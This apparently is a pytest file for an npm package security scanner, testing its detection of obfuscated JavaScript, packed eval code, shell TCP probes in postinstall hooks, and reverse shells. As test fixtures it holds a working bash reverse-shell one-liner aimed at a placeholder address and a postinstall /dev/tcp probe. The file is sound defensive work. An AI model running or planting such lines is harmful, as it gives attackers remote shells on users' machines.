"""Static signals distinguish executable code from ordinary package data."""

import pytest
from hyena_dast.eligibility import select_candidate
from hyena_sast import analyze
from hyena_sast.npm_patterns import scan_content_for_patterns

from tests.sast.test_analyzer import prepared_for, write_package


@pytest.mark.parametrize(
    "source",
    [
        'const chunk = "_0x4f2a1b";\n',
        "const chunk = `_0x4f2a1b`;\n",
        "const pattern = /_0x4f2a1b/;\n",
    ],
)
def test_obfuscated_identifier_does_not_match_javascript_data(source):
    hits = scan_content_for_patterns(source, javascript=True)
    assert not {hit.pattern.id for hit in hits if hit.pattern.id.startswith("obfuscated-")}


def test_obfuscated_identifier_still_matches_code():
    hits = scan_content_for_patterns(
        "const _0x4f2a1b = 1; console.log(_0x4f2a1b);\n", javascript=True
    )
    assert "obfuscated-identifiers" in {hit.pattern.id for hit in hits}


def test_obfuscated_identifier_rule_is_javascript_specific():
    hits = scan_content_for_patterns("value = _0x4f2a1b\n")
    assert "obfuscated-identifiers" not in {hit.pattern.id for hit in hits}


def test_obfuscated_literal_executed_as_code_is_kept():
    source = 'eval(function(p,a,c,k,e,d){return p;}("_0x4f2a1b", 1, 2, 3, 4, 5));'
    hits = scan_content_for_patterns(source, javascript=True)
    assert "obfuscated-literal-execution" in {hit.pattern.id for hit in hits}
    assert "obfuscated-identifiers" not in {hit.pattern.id for hit in hits}


@pytest.mark.parametrize(
    "source",
    [
        'const chunk = "_0x4f2a1b"; eval("1 + 1");',
        'eval("1 + 1", "_0x4f2a1b");',
        'const pattern = /_0x4f2a1b/; eval("1 + 1");',
    ],
)
def test_unrelated_eval_does_not_promote_obfuscated_literal(source):
    hits = scan_content_for_patterns(source, javascript=True)
    assert "obfuscated-literal-execution" not in {hit.pattern.id for hit in hits}


def test_shell_port_probe_is_not_a_reverse_shell():
    hits = scan_content_for_patterns('bash -lc "true >/dev/tcp/198.51.100.7/443"')
    assert "reverse-shell" not in {hit.pattern.id for hit in hits}
    assert "shell-tcp-connect" in {hit.pattern.id for hit in hits}


def test_shell_tcp_probe_keeps_install_package_eligible_for_dast(tmp_path):
    write_package(tmp_path, scripts={"postinstall": 'bash -lc "true >/dev/tcp/198.51.100.7/443"'})
    bundle = analyze(prepared_for(tmp_path))
    signal = next(s for s in bundle.signals if s.signal_type == "shell-tcp-connect")
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "postinstall"
    assert "reverse-shell" not in {s.signal_type for s in bundle.signals}
    summary = next(s for s in bundle.signals if s.signal_type == "sast-summary")
    assert summary.payload["verdict_hint"] == "escalate_to_dast"
    assert select_candidate(bundle, ecosystem="npm").status.value == "selected"


def test_loopback_probe_is_not_an_outbound_tcp_signal():
    hits = scan_content_for_patterns('bash -lc "true >/dev/tcp/[::1]/443"')
    assert not {hit.pattern.id for hit in hits} & {"reverse-shell", "shell-tcp-connect"}


def test_shell_stdio_redirect_to_socket_remains_a_reverse_shell():
    hits = scan_content_for_patterns("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1")
    assert "reverse-shell" in {hit.pattern.id for hit in hits}
